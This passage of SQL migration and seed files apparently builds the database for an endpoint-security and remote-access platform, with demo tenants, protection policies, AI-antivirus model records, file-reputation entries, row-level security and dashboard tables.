  insert into host (tenant_id,pool_id,hostname,os_family,os_version,kernel,arch,state,health_score,agent_version)
   values (t_acme,pool_design,'MAC-BUILD-01','macos','15.5','Darwin 24.5.0','arm64','healthy',97,'4.2.1')
   returning id into h5;

  -- policy bindings that reproduce the portal's provenance chains
  insert into setting_binding (tenant_id,setting_key,scope_kind,scope_id,value,locked,reason) values
   (t_acme,'session.idle_timeout_min','system',null,'30',false,'baseline'),
   (t_acme,'session.idle_timeout_min','access_role',r_base,'30',false,'baseline'),
   (t_acme,'session.idle_timeout_min','access_role',r_fin,'15',false,'finance tightening'),
   (t_acme,'redirect.clipboard_out','system',null,'true',false,'baseline'),
   (t_acme,'redirect.clipboard_out','user',p_priya,'false',true,'DLP — payroll access'),
   (t_acme,'security.allowed_countries','access_role',r_base,'["IN","AE","SG","GB"]',false,'corporate'),
   (t_acme,'security.allowed_countries','access_role',r_fin,'["IN","AE"]',false,'finance restriction'),
   (t_acme,'redirect.drives','system',null,'false',true,'locked estate-wide'),
   (t_acme,'dlp.watermark_enabled','access_role',r_fin,'true',false,'finance'),
   (t_acme,'linux.allow_sudo','access_role',r_contract,'false',true,'contractors never sudo'),
   (t_acme,'macos.fda_required','system',null,'true',false,'agent requirement');

  -- licences
  insert into license (tenant_id,license_key,edition,model,seats,modules,valid_from,valid_until,support_until,state)
   values (t_acme,'CTDL-ULTM-8H2K-9QX4-MN71','ultimate','subscription',250,
           '{access,security,support,monitor,ai,msp}','2026-01-01','2026-12-31','2026-12-31','active')
   returning id into lic;
  insert into license (tenant_id,license_key,edition,model,seats,modules,valid_from,support_until,state) values
   (t_acme,'CTDL-ENTP-4B7C-2LK9-PQ33','enterprise','perpetual',100,
    '{access,security,monitor}','2025-06-14','2026-06-14','support-expiring'),
   (t_nova,'CTDL-WEBM-1F5D-8ZT2-VV08','web_mobile','subscription',50,
    '{access}','2026-04-01','2027-03-31','active'),
   (t_pixel,'CTDL-DSKT-7C3A-0RM6-HH92','desktop','perpetual',25,
    '{access}','2024-11-02','2025-11-02','unsupported'),
   (t_harbour,'CTDL-TRIA-9K1P-5WD3-XY45','ultimate','trial',5,
    '{access,security,support,monitor,ai}','2026-07-20','2026-08-04','trial');

  insert into license_activation (license_id, host_id, fingerprint) values
   (lic, h1, 'sha256:a1b2c3d4'), (lic, h2, 'sha256:e5f6a7b8'), (lic, h4, 'sha256:c9d0e1f2');

  insert into subscription_plan (tenant_id, edition, seats, unit_price_usd, renews_on, state) values
   (t_acme,'ultimate',350,7.00,'2026-12-31','active'),
   (t_nova,'web_mobile',50,4.20,'2027-03-31','active'),
   (t_harbour,'ultimate',5,0,'2026-08-04','trial'),
   (t_meridian,'enterprise',120,7.83,'2026-10-15','past_due');

  -- threat engines
  insert into threat_engine (tenant_id, kind, enabled, threshold, action_at_threshold, model_version) values
   (t_acme,'signature',true,80,'terminate','sig-1.24M'),
   (t_acme,'iprep',true,75,'terminate','feeds-7'),
   (t_acme,'behavioral',true,65,'stepup_mfa','v9'),
   (t_acme,'autoresponse',true,70,'terminate',null);

  insert into behavior_baseline (principal_id, tenant_id, samples, logon_hour_mean, logon_hour_std,
                                 countries, app_mix, session_minutes_mean, egress_bytes_p95, model_version)
   values (p_priya, t_acme, 84, 9.0, 0.37, '{"IN":0.96,"AE":0.04}',
           '{"Excel":0.61,"ERP":0.28,"Outlook":0.11}', 192, 18874368, 'v9');

  -- provisioning template
  insert into provisioning_template (tenant_id, name) values (t_acme,'default');

  -- local users across all three platforms
  insert into local_user (tenant_id,host_id,os_family,username,full_name,primary_group,
                          access_role_id,mfa_required,state,rotate_days,password_set_at,expires_on,login_shell)
   values
   (t_acme,h2,'windows','svc_erp_batch','ERP Batch Service','Users',null,false,'enabled',90,now()-interval '12 days',null,null),
   (t_acme,h1,'windows','kiosk_recep','Reception Kiosk','Remote Desktop Users',r_base,false,'enabled',90,now()-interval '88 days','2026-12-31',null),
   (t_acme,h3,'windows','vendor_bpo01','BPO Vendor 01','Remote Desktop Users',r_contract,true,'enabled',90,now()-interval '4 days','2026-09-30',null),
   (t_acme,h1,'windows','audit_ro','Auditor Read-Only','Users',null,true,'disabled',90,now()-interval '210 days',null,null),
   (t_acme,h4,'linux','tmp_engineer','Temp Field Engineer','citadel-users',r_contract,true,'locked',90,now()-interval '31 days','2026-08-05','/bin/bash'),
   (t_acme,h4,'linux','svc_render','Render Farm Service','render',null,false,'enabled',180,now()-interval '9 days',null,'/usr/sbin/nologin'),
   (t_acme,h5,'macos','build_agent','CI Build Agent','staff',null,false,'enabled',90,now()-interval '15 days',null,'/bin/zsh');

  -- support estate
  insert into support_computer (tenant_id,name,group_name,os_family,mode,state,wol_enabled) values
   (t_acme,'Pune-Reception-PC','Branch-Offices','windows','unattended','asleep',true),
   (t_acme,'Nikhil Desai laptop','Field-Sales','macos','attended','online',false),
   (t_acme,'SRV-BACKUP-01','Infrastructure','linux','unattended','online',true);

  -- retention
  insert into retention_policy (tenant_id,stream,retain_days,archive_target) values
   (t_acme,'audit',2555,'s3://citadel-audit-archive/acme'),
   (t_acme,'telemetry',90,null),
   (t_acme,'recording',365,'s3://citadel-recordings/acme');

  -- genesis audit events (chained)
  perform audit_append(t_acme,'system','system.bootstrap','success','notice',
    jsonb_build_object('kind','system','display_name','citadel'),
    jsonb_build_object('kind','tenant','name','Acme India'));
  perform audit_append(t_acme,'policy','policy.snapshot_created','success','info',
    jsonb_build_object('kind','system','display_name','citadel'),
    jsonb_build_object('kind','policy','name','v1 baseline'));
end $$;

```


## `20260729000600_endpoint.sql`

```sql
-- ============================================================================
-- CITADEL — 0600 PHASE 1 MODULES
-- Endpoint Security (EPS) · AI Antivirus (AAV) · Dashboard (DSH)
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type protection_state as enum ('protected','degraded','at_risk','unknown','disabled');
  create type scan_kind        as enum ('on_access','scheduled','on_demand','removable','boot');
  create type scan_state       as enum ('queued','running','completed','failed','cancelled','throttled');
  create type quarantine_state as enum ('quarantined','restored','deleted','expired','pending_upload');
  create type verdict_t        as enum ('clean','malicious','suspicious','unknown','pup');
  create type model_ring       as enum ('shadow','canary','early','broad','fleet','retired');
  create type detect_engine    as enum ('signature','static_ml','behavioral','reputation','fusion');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- ENDPOINT SECURITY
-- ==========================================================================

-- Protection policy: the config bundle an endpoint enforces.
create table protection_policy (
  id                 uuid primary key default gen_random_uuid(),
  tenant_id          uuid not null references tenant(id) on delete cascade,
  name               text not null,
  description        text,
  os_family          os_family[] not null default '{windows,linux,macos}',
  -- engines
  realtime_enabled   boolean not null default true,
  behavioral_enabled boolean not null default true,
  ml_enabled         boolean not null default true,
  reputation_enabled boolean not null default true,
  selfprotect_enabled boolean not null default true,
  exploit_mitigation boolean not null default true,
  -- scanning
  scan_archives      boolean not null default true,
  scan_removable     boolean not null default true,
  scan_network_drives boolean not null default false,
  max_file_size_mb   integer not null default 128,
  -- resource discipline (agent must yield to the user)
  cpu_budget_pct     smallint not null default 25 check (cpu_budget_pct between 1 and 100),
  io_budget_mbps     integer not null default 40,
  throttle_on_battery boolean not null default true,
  throttle_on_user_active boolean not null default true,
  -- response
  on_malware         text not null default 'quarantine'
                     check (on_malware in ('report','quarantine','delete','block')),
  on_pup             text not null default 'report'
                     check (on_pup in ('report','quarantine','delete','block','ignore')),
  quarantine_days    integer not null default 30,
  -- content freshness thresholds (BR: 72h warn, 7d non-compliant)
  content_warn_hours integer not null default 72,
  content_fail_hours integer not null default 168,
  is_default         boolean not null default false,
  enabled            boolean not null default true,
  created_by         uuid references principal(id),
  created_at         timestamptz not null default now(),
  updated_at         timestamptz not null default now(),
  unique (tenant_id, name)
);
create unique index protection_policy_default_uq on protection_policy (tenant_id)
  where is_default;

-- Which hosts a policy targets (static or by dynamic rule).
create table protection_assignment (
  id          uuid primary key default gen_random_uuid(),
  policy_id   uuid not null references protection_policy(id) on delete cascade,
  scope_kind  text not null check (scope_kind in ('host','host_pool','site','tenant','rule')),
  scope_id    uuid,
  expression  jsonb,
  priority    integer not null default 100,
  created_at  timestamptz not null default now()
);
create index protection_assignment_idx on protection_assignment (policy_id, scope_kind);

-- Per-endpoint protection posture. One row per host.
create table endpoint_state (
  host_id            uuid primary key references host(id) on delete cascade,
  tenant_id          uuid not null references tenant(id) on delete cascade,
  policy_id          uuid references protection_policy(id) on delete set null,
  state              protection_state not null default 'unknown',
  realtime_active    boolean not null default false,
  behavioral_active  boolean not null default false,
  ml_active          boolean not null default false,
  selfprotect_active boolean not null default false,
  -- content
  signature_version  text,
  signature_updated_at timestamptz,
  model_version      text,
  engine_version     text,
  -- counters
  detections_total   bigint not null default 0,
  detections_7d      integer not null default 0,
  quarantine_count   integer not null default 0,
  last_scan_at       timestamptz,
  last_scan_result   text,
  tamper_attempts    integer not null default 0,
  isolated           boolean not null default false,
  isolated_at        timestamptz,
  isolated_by        uuid references principal(id),
  updated_at         timestamptz not null default now()
);
create index endpoint_state_tenant_idx on endpoint_state (tenant_id, state);
create index endpoint_state_stale_idx on endpoint_state (tenant_id, signature_updated_at);

-- Content freshness is computed, never stored, so it cannot go stale itself.
create or replace function endpoint_content_age_hours(e endpoint_state)
returns numeric language sql stable as $$
  select case when e.signature_updated_at is null then null
    else round(extract(epoch from (now() - e.signature_updated_at)) / 3600.0, 1) end;
$$;

-- BR EPS-BR-01: "protected" requires realtime + behavioural + self-protection.
create or replace function endpoint_effective_state(e endpoint_state, p protection_policy)
returns protection_state language sql stable as $$
  select case
    when e.isolated then 'degraded'::protection_state
    when p.id is null then 'unknown'::protection_state
    when not p.enabled then 'disabled'::protection_state
    when e.realtime_active and e.behavioral_active and e.selfprotect_active
         and coalesce(endpoint_content_age_hours(e), 1e9) <= p.content_warn_hours
      then 'protected'::protection_state
    when coalesce(endpoint_content_age_hours(e), 1e9) > p.content_fail_hours
      then 'at_risk'::protection_state
    when e.realtime_active then 'degraded'::protection_state
    else 'at_risk'::protection_state
  end;
$$;

create table scan_job (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  host_id      uuid not null references host(id) on delete cascade,
  kind         scan_kind not null,
  scope        jsonb not null default '{}',
  state        scan_state not null default 'queued',
  files_scanned bigint not null default 0,
  threats_found integer not null default 0,
  coverage_pct  numeric(5,2),
  requested_by uuid references principal(id),
  started_at   timestamptz,
  completed_at timestamptz,
  duration_s   integer,
  error        text,
  created_at   timestamptz not null default now()
);
create index scan_job_host_idx on scan_job (host_id, created_at desc);
create index scan_job_state_idx on scan_job (tenant_id, state) where state in ('queued','running');

create table quarantine_item (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  host_id       uuid not null references host(id) on delete cascade,
  file_path     text not null,
  file_name     text not null,
  file_size     bigint,
  sha256        text not null,
  threat_name   text,
  engine        detect_engine not null,
  verdict       verdict_t not null default 'malicious',
  state         quarantine_state not null default 'quarantined',
  storage_ref   text,
  quarantined_at timestamptz not null default now(),
  expires_at    timestamptz,
  restored_at   timestamptz,
  restored_by   uuid references principal(id),
  deleted_at    timestamptz,
  deleted_by    uuid references principal(id)
);
create index quarantine_host_idx on quarantine_item (host_id, quarantined_at desc);
create index quarantine_state_idx on quarantine_item (tenant_id, state);
create index quarantine_hash_idx on quarantine_item (sha256);

-- BR EPS-BR-03: exclusions are time-bounded and justified.
create table scan_exclusion (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  policy_id     uuid references protection_policy(id) on delete cascade,
  host_id       uuid references host(id) on delete cascade,
  kind          text not null check (kind in ('path','extension','process','hash','signer')),
  pattern       text not null,
  os_family     os_family[] not null default '{windows,linux,macos}',
  justification text not null,
  owner_id      uuid references principal(id),
  expires_on    date not null,
  approved_by   uuid references principal(id),
  created_by    uuid references principal(id),
  created_at    timestamptz not null default now(),
  revoked_at    timestamptz,
  constraint exclusion_target check (policy_id is not null or host_id is not null)
);
create index exclusion_active_idx on scan_exclusion (tenant_id, expires_on)
  where revoked_at is null;

create table tamper_event (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  host_id     uuid not null references host(id) on delete cascade,
  kind        text not null check (kind in
                ('service_stop','driver_unload','file_delete','config_modify',
                 'registry_modify','process_kill','uninstall_attempt')),
  actor       text,
  blocked     boolean not null default true,
  detail      jsonb not null default '{}',
  occurred_at timestamptz not null default now()
);
create index tamper_host_idx on tamper_event (host_id, occurred_at desc);

-- ==========================================================================
-- AI ANTIVIRUS
-- ==========================================================================

create table av_model (
  id            uuid primary key default gen_random_uuid(),
  version       text not null unique,
  kind          text not null check (kind in ('static','behavioral','ensemble')),
  os_family     os_family[] not null default '{windows,linux,macos}',
  artifact_ref  text not null,
  signature     text not null,             -- HSM signature; unsigned never loads
  size_bytes    bigint,
  -- validation metrics captured before any promotion
  precision_pct numeric(5,2),
  recall_pct    numeric(5,2),
  fp_rate_pct   numeric(6,4),
  trained_at    timestamptz,
  published_at  timestamptz not null default now(),
  notes         text
);

-- Ring assignment per tenant; a model may be shadow here and fleet there.
create table av_model_deployment (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  model_id      uuid not null references av_model(id) on delete cascade,
  ring          model_ring not null default 'shadow',
  pinned        boolean not null default false,
  -- live measurement drives automatic rollback
  observed_fp_rate numeric(6,4),
  observed_verdicts bigint not null default 0,
  fp_threshold_pct numeric(6,4) not null default 0.05,
  promoted_by   uuid references principal(id),
  promoted_at   timestamptz not null default now(),
  rolled_back_at timestamptz,
  rollback_reason text,
  unique (tenant_id, model_id)
);
create index av_deploy_ring_idx on av_model_deployment (tenant_id, ring)
  where rolled_back_at is null;

create table av_verdict (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  host_id      uuid references host(id) on delete set null,
  model_id     uuid references av_model(id) on delete set null,
  engine       detect_engine not null,
  sha256       text not null,
  file_name    text,
  file_path    text,
  verdict      verdict_t not null,
  confidence   smallint not null check (confidence between 0 and 100),
  -- BR AAV-BR-01: every block records why
  features     jsonb not null default '[]',
  shadow_mode  boolean not null default false,
  action_taken text,
  latency_ms   integer,
  threat_name  text,
  created_at   timestamptz not null default now()
);
create index av_verdict_time_idx on av_verdict (tenant_id, created_at desc);
create index av_verdict_hash_idx on av_verdict (sha256);
create index av_verdict_shadow_idx on av_verdict (tenant_id, shadow_mode, created_at desc);

create table av_feedback (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  verdict_id   uuid references av_verdict(id) on delete set null,
  sha256       text not null,
  reported_as  verdict_t not null,
  reason       text,
  submitted_by uuid references principal(id),
  submitted_at timestamptz not null default now(),
  processed_at timestamptz,
  similar_rescored integer
);
create index av_feedback_idx on av_feedback (tenant_id, submitted_at desc);

-- File reputation cache, populated locally and from feeds.
create table file_reputation (
  sha256      text primary key,
  verdict     verdict_t not null,
  score       smallint check (score between 0 and 100),
  prevalence  bigint not null default 0,
  first_seen  timestamptz not null default now(),
  last_seen   timestamptz not null default now(),
  sources     text[] not null default '{}',
  threat_name text
);

-- ==========================================================================
-- DASHBOARD
-- ==========================================================================

create table dashboard (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  slug        text not null,
  owner_id    uuid references principal(id) on delete set null,
  role_default text,                       -- admin_role name this is default for
  layout      jsonb not null default '[]',
  is_shared   boolean not null default false,
  is_builtin  boolean not null default false,
  created_at  timestamptz not null default now(),
  updated_at  timestamptz not null default now(),
  unique (tenant_id, slug)
);

create table dashboard_widget (
  id           uuid primary key default gen_random_uuid(),
  dashboard_id uuid not null references dashboard(id) on delete cascade,
  kind         text not null check (kind in
                 ('counter','timeseries','distribution','table','map','status_grid','sparkline','gauge')),
  title        text not null,
  source       text not null,              -- named query key
  params       jsonb not null default '{}',
  position     jsonb not null default '{}',
  -- BR DSH-BR-01: a widget must be able to state its own freshness
  refresh_seconds integer not null default 60,
  drill_to     text,
  required_permission text references permission(key),
  created_at   timestamptz not null default now()
);
create index dashboard_widget_idx on dashboard_widget (dashboard_id);

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['protection_policy','endpoint_state','scan_job','quarantine_item',
                     'scan_exclusion','tamper_event','av_model_deployment','av_verdict',
                     'av_feedback','dashboard'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

-- child tables inherit through their parent
do $$
declare i int;
  child text[][] := array[
    array['protection_assignment','protection_policy','policy_id'],
    array['dashboard_widget','dashboard','dashboard_id']
  ];
begin
  for i in 1 .. array_length(child,1) loop
    execute format('alter table %I enable row level security', child[i][1]);
    execute format('drop policy if exists tenant_isolation on %I', child[i][1]);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or exists (
        select 1 from %I p where p.id = %I.%I and p.tenant_id = current_tenant()))
      with check (is_service_role() or exists (
        select 1 from %I p where p.id = %I.%I and p.tenant_id = current_tenant()))$f$,
      child[i][1], child[i][2], child[i][1], child[i][3],
      child[i][2], child[i][1], child[i][3]);
  end loop;
end $$;

-- global reference: models and file reputation
do $$
declare t text;
begin
  foreach t in array array['av_model','file_reputation'] loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists ref_read on %I', t);
    execute format('create policy ref_read on %I for select using (true)', t);
    execute format('drop policy if exists ref_write on %I', t);
    execute format($f$create policy ref_write on %I for all
      using (is_service_role()) with check (is_service_role())$f$, t);
  end loop;
end $$;

-- ==========================================================================
-- VIEWS
-- ==========================================================================
create or replace view v_endpoint_posture as
select e.host_id, e.tenant_id, h.hostname, h.os_family, h.os_version,
       hp.name as pool, p.name as policy_name,
       endpoint_effective_state(e, p) as effective_state,
       e.state as reported_state,
       e.realtime_active, e.behavioral_active, e.ml_active, e.selfprotect_active,
       e.signature_version, e.model_version,
       endpoint_content_age_hours(e) as content_age_hours,
       (endpoint_content_age_hours(e) > coalesce(p.content_warn_hours, 72)) as content_stale,
       (endpoint_content_age_hours(e) > coalesce(p.content_fail_hours, 168)) as content_failed,
       e.detections_7d, e.quarantine_count, e.tamper_attempts,
       e.isolated, e.last_scan_at, h.last_heartbeat,
       (h.last_heartbeat < now() - interval '15 minutes') as heartbeat_stale
  from endpoint_state e
  join host h on h.id = e.host_id
  left join host_pool hp on hp.id = h.pool_id
  left join protection_policy p on p.id = e.policy_id;

create or replace view v_av_model_status as
select d.tenant_id, m.version, m.kind, m.os_family, d.ring, d.pinned,
       m.precision_pct, m.recall_pct, m.fp_rate_pct,
       d.observed_fp_rate, d.observed_verdicts, d.fp_threshold_pct,
       (d.observed_fp_rate > d.fp_threshold_pct) as fp_regression,
       d.promoted_at, d.rolled_back_at, d.rollback_reason
  from av_model_deployment d
  join av_model m on m.id = d.model_id;

-- ==========================================================================
-- FUNCTIONS
-- ==========================================================================

-- Resolve which protection policy applies to a host.
-- Precedence: host > pool > site > tenant default.
create or replace function resolve_protection_policy(p_host uuid)
returns table (policy_id uuid, policy_name text, matched_scope text)
language sql stable as $$
  with h as (select id, tenant_id, pool_id from host where id = p_host),
  candidates as (
    select pp.id, pp.name, a.scope_kind, a.priority,
           case a.scope_kind when 'host' then 40 when 'host_pool' then 30
                             when 'site' then 20 else 10 end as rank
      from protection_assignment a
      join protection_policy pp on pp.id = a.policy_id and pp.enabled
      join h on true
     where (a.scope_kind = 'host'      and a.scope_id = h.id)
        or (a.scope_kind = 'host_pool' and a.scope_id = h.pool_id)
        or (a.scope_kind = 'tenant'    and a.scope_id = h.tenant_id)
    union all
    select pp.id, pp.name, 'default', 0, 5
      from protection_policy pp join h on pp.tenant_id = h.tenant_id
     where pp.is_default and pp.enabled
  )
  select id, name, scope_kind from candidates
  order by rank desc, priority desc limit 1;
$$;

-- Fleet posture rollup, used by the dashboard.
create or replace function endpoint_posture_summary(p_tenant uuid)
returns table (
  total integer, protected integer, degraded integer, at_risk integer,
  unknown integer, isolated integer, content_stale integer, heartbeat_stale integer,
  coverage_pct numeric
) language sql stable as $$
  select count(*)::int,
         count(*) filter (where effective_state = 'protected')::int,
         count(*) filter (where effective_state = 'degraded')::int,
         count(*) filter (where effective_state = 'at_risk')::int,
         count(*) filter (where effective_state = 'unknown')::int,
         count(*) filter (where isolated)::int,
         count(*) filter (where content_stale)::int,
         count(*) filter (where heartbeat_stale)::int,
         round(100.0 * count(*) filter (where effective_state = 'protected')
               / nullif(count(*), 0), 1)
    from v_endpoint_posture where tenant_id = p_tenant;
$$;

-- Which model a host should run, honouring ring and pinning.
create or replace function active_model_for_host(p_host uuid)
returns table (model_id uuid, version text, ring model_ring, shadow boolean)
language sql stable as $$
  select m.id, m.version, d.ring, (d.ring = 'shadow')
    from host h
    join av_model_deployment d on d.tenant_id = h.tenant_id and d.rolled_back_at is null
    join av_model m on m.id = d.model_id
   where h.id = p_host
     and h.os_family = any(m.os_family)
   order by d.pinned desc,
            array_position(array['fleet','broad','early','canary','shadow']::model_ring[], d.ring),
            m.published_at desc
   limit 1;
$$;

-- AAV-BR-03: automatic rollback on false-positive regression.
create or replace function check_model_regression(p_tenant uuid)
returns table (model_version text, ring model_ring, observed numeric,
               threshold numeric, action text)
language plpgsql as $$
declare r record;
begin
  for r in
    select d.id, m.version, d.ring, d.observed_fp_rate, d.fp_threshold_pct
      from av_model_deployment d join av_model m on m.id = d.model_id
     where d.tenant_id = p_tenant and d.rolled_back_at is null
       and d.ring <> 'shadow' and not d.pinned
       and d.observed_verdicts >= 100
       and d.observed_fp_rate > d.fp_threshold_pct
  loop
    update av_model_deployment
       set rolled_back_at = now(),
           rollback_reason = format('FP rate %s%% exceeded threshold %s%%',
                                    r.observed_fp_rate, r.fp_threshold_pct)
     where id = r.id;
    return query select r.version, r.ring, r.observed_fp_rate,
                        r.fp_threshold_pct, 'rolled_back'::text;
  end loop;
end $$;

-- Exclusions expire; EPS-BR-03.
create or replace function expire_scan_exclusions(p_tenant uuid)
returns integer language plpgsql as $$
declare n integer;
begin
  update scan_exclusion set revoked_at = now()
   where tenant_id = p_tenant and revoked_at is null and expires_on < current_date;
  get diagnostics n = row_count;
  return n;
end $$;

-- ==========================================================================
-- Fix: v_live_session returned roles in arbitrary order, so a console showing
-- "the" role displayed whichever the aggregate happened to emit first.
-- Order by priority descending so the most specific role leads.
-- ==========================================================================
create or replace view v_live_session as
select s.id as session_id, s.tenant_id, p.display_name as user_name, p.upn,
       s.state, s.client_kind, s.source_ip, s.geo_country, s.geo_city, s.source_isp,
       d.friendly_name as devi
```


## `20260729000700_endpoint_seed.sql`

```sql
-- ============================================================================
-- CITADEL — 0700 PHASE 1 SEED
-- Permissions, models, protection policies, endpoint state, dashboards.
-- ============================================================================
set search_path = citadel, public;

-- ------------------------------------------------------------ permissions --
insert into permission (key, category, description, risk) values
 ('endpoint.view','endpoint','View endpoint inventory and posture','normal'),
 ('endpoint.policy.write','endpoint','Create and edit protection policies','sensitive'),
 ('endpoint.scan.trigger','endpoint','Trigger on-demand scans','normal'),
 ('endpoint.quarantine.restore','endpoint','Restore a quarantined item','sensitive'),
 ('endpoint.quarantine.delete','endpoint','Permanently delete quarantined evidence','critical'),
 ('endpoint.exclusion.write','endpoint','Add or modify scan exclusions','critical'),
 ('endpoint.isolate','endpoint','Isolate or release a host','sensitive'),
 ('endpoint.selfprotect.disable','endpoint','Temporarily disable agent self-protection','critical'),
 ('aav.view','ai','View AI engine state and detections','normal'),
 ('aav.model.deploy','ai','Promote a model to a deployment ring','sensitive'),
 ('aav.model.pin','ai','Pin or roll back a model version','sensitive'),
 ('aav.shadow.toggle','ai','Switch a model between shadow and enforce','sensitive'),
 ('aav.feedback.submit','ai','Submit false-positive feedback','normal'),
 ('aav.engine.disable','ai','Disable an AI detection engine','critical'),
 ('dashboard.view','platform','View dashboards','normal'),
 ('dashboard.create','platform','Create personal dashboards','normal'),
 ('dashboard.share','platform','Share a dashboard','normal'),
 ('dashboard.default.write','platform','Change role default dashboards','sensitive')
on conflict (key) do nothing;

-- --------------------------------------------------------------- AV models --
insert into av_model (version, kind, os_family, artifact_ref, signature,
                      size_bytes, precision_pct, recall_pct, fp_rate_pct, trained_at) values
 ('static-2026.07.1','static','{windows,linux,macos}',
  's3://citadel-models/static-2026.07.1.onnx','hsm:sha256:8f2c4a1b',
  47185920, 99.21, 98.44, 0.0082, '2026-07-01'),
 ('static-2026.06.3','static','{windows,linux,macos}',
  's3://citadel-models/static-2026.06.3.onnx','hsm:sha256:1ab97e30',
  46137344, 99.05, 97.98, 0.0094, '2026-06-15'),
 ('behavioral-v9','behavioral','{windows,linux,macos}',
  's3://citadel-models/behavioral-v9.onnx','hsm:sha256:c40d2f88',
  22020096, 94.10, 91.30, 0.0410, '2026-07-10'),
 ('behavioral-v10-rc','behavioral','{windows,linux,macos}',
  's3://citadel-models/behavioral-v10-rc.onnx','hsm:sha256:77e1b904',
  23068672, 95.60, 93.10, 0.0350, '2026-07-25')
on conflict (version) do nothing;

-- --------------------------------------------------------- file reputation --
insert into file_reputation (sha256, verdict, score, prevalence, sources, threat_name) values
 ('9d1c4f8a2b3e5d7c1a0f6e8b4d2c9a7f3e5b1d8c6a4f2e0b9d7c5a3f1e8b6d4c','malicious',98,14829,
  '{citadel,virustotal}','Trojan.Generic.KD'),
 ('4b8a1e93c7d5f2a0b6e4c8d1f3a5b7c9e2d4f6a8b0c2e4d6f8a0b2c4e6d8f0a2','malicious',95,3021,
  '{citadel}','Ransom.Conti'),
 ('e10b3f7a9c2d5b8e1a4f7c0d3b6e9a2f5c8d1b4e7a0f3c6d9b2e5a8f1c4d7b0e','clean',2,982441,
  '{microsoft,citadel}',null),
 ('2fd7a4c1e8b5f2d9a6c3e0b7d4f1a8c5e2b9d6f3a0c7e4b1d8f5a2c9e6b3d0f7','pup',61,4410,
  '{citadel}','PUA.BundleInstaller')
on conflict (sha256) do nothing;

-- ============================================================================
-- DEMO TENANT WIRING
-- ============================================================================
do $$
declare
  t_acme uuid; t_nova uuid;
  p_ravi uuid;
  pol_std uuid; pol_srv uuid; pol_dev uuid;
  h1 uuid; h2 uuid; h3 uuid; h4 uuid; h5 uuid;
  m_static uuid; m_static_old uuid; m_beh uuid; m_beh_rc uuid;
  d_soc uuid; d_exec uuid;
  ar_sec uuid; ar_super uuid; ar_l1 uuid;
begin
  select id into t_acme from tenant where slug='acme-india';
  select id into t_nova from tenant where slug='nova-textiles';
  select id into p_ravi from principal where upn='ravi.menon@acme.co.in';
  select id into h1 from host where hostname='SRV-APP-01';
  select id into h2 from host where hostname='SRV-APP-02';
  select id into h3 from host where hostname='SRV-APP-03';
  select id into h4 from host where hostname='LNX-CAD-01';
  select id into h5 from host where hostname='MAC-BUILD-01';
  select id into m_static     from av_model where version='static-2026.07.1';
  select id into m_static_old from av_model where version='static-2026.06.3';
  select id into m_beh        from av_model where version='behavioral-v9';
  select id into m_beh_rc     from av_model where version='behavioral-v10-rc';
  select id into ar_sec   from admin_role where tenant_id=t_acme and name='Security Officer';
  select id into ar_super from admin_role where tenant_id=t_acme and name='Super Admin';
  select id into ar_l1    from admin_role where tenant_id=t_acme and name='Helpdesk L1';

  -- grant the new permissions to existing roles
  insert into admin_role_permission (role_id, permission_key, effect)
    select ar_super, key, 'allow' from permission
     where key like 'endpoint.%' or key like 'aav.%' or key like 'dashboard.%'
    on conflict do nothing;

  insert into admin_role_permission (role_id, permission_key, effect) values
    (ar_sec,'endpoint.view','allow'),(ar_sec,'endpoint.policy.write','allow'),
    (ar_sec,'endpoint.scan.trigger','allow'),(ar_sec,'endpoint.quarantine.restore','allow'),
    (ar_sec,'endpoint.isolate','allow'),(ar_sec,'aav.view','allow'),
    (ar_sec,'aav.model.deploy','allow'),(ar_sec,'aav.shadow.toggle','allow'),
    (ar_sec,'aav.feedback.submit','allow'),(ar_sec,'dashboard.view','allow'),
    (ar_sec,'dashboard.create','allow'),(ar_sec,'dashboard.share','allow'),
    -- separation of duties holds for the new critical permissions too
    (ar_sec,'endpoint.quarantine.delete','deny'),
    (ar_sec,'endpoint.selfprotect.disable','deny'),
    (ar_l1,'endpoint.view','allow'),(ar_l1,'dashboard.view','allow'),
    (ar_l1,'endpoint.scan.trigger','allow')
    on conflict do nothing;

  -- ---------------------------------------------------- protection policies --
  insert into protection_policy (tenant_id, name, description, os_family, is_default,
                                 cpu_budget_pct, on_malware, quarantine_days)
   values (t_acme,'Standard Workstation','Baseline for user endpoints',
           '{windows,linux,macos}', true, 25, 'quarantine', 30)
   returning id into pol_std;

  insert into protection_policy (tenant_id, name, description, os_family,
                                 cpu_budget_pct, io_budget_mbps, scan_removable,
                                 throttle_on_user_active, on_malware, content_warn_hours)
   values (t_acme,'Server Hardened','Servers: tighter response, lower interactive throttling',
           '{windows,linux}', 40, 80, false, false, 'block', 48)
   returning id into pol_srv;

  insert into protection_policy (tenant_id, name, description, os_family,
                                 cpu_budget_pct, exploit_mitigation, on_pup)
   values (t_acme,'Developer Workstation','Build machines: PUP tolerated, exploit mitigation on',
           '{linux,macos}', 20, true, 'report')
   returning id into pol_dev;

  insert into protection_assignment (policy_id, scope_kind, scope_id, priority) values
   (pol_std, 'tenant',    t_acme, 10),
   (pol_srv, 'host',      h1, 100),
   (pol_srv, 'host',      h2, 100),
   (pol_srv, 'host',      h3, 100),
   (pol_dev, 'host',      h4, 100),
   (pol_dev, 'host',      h5, 100);

  -- --------------------------------------------------------- endpoint state --
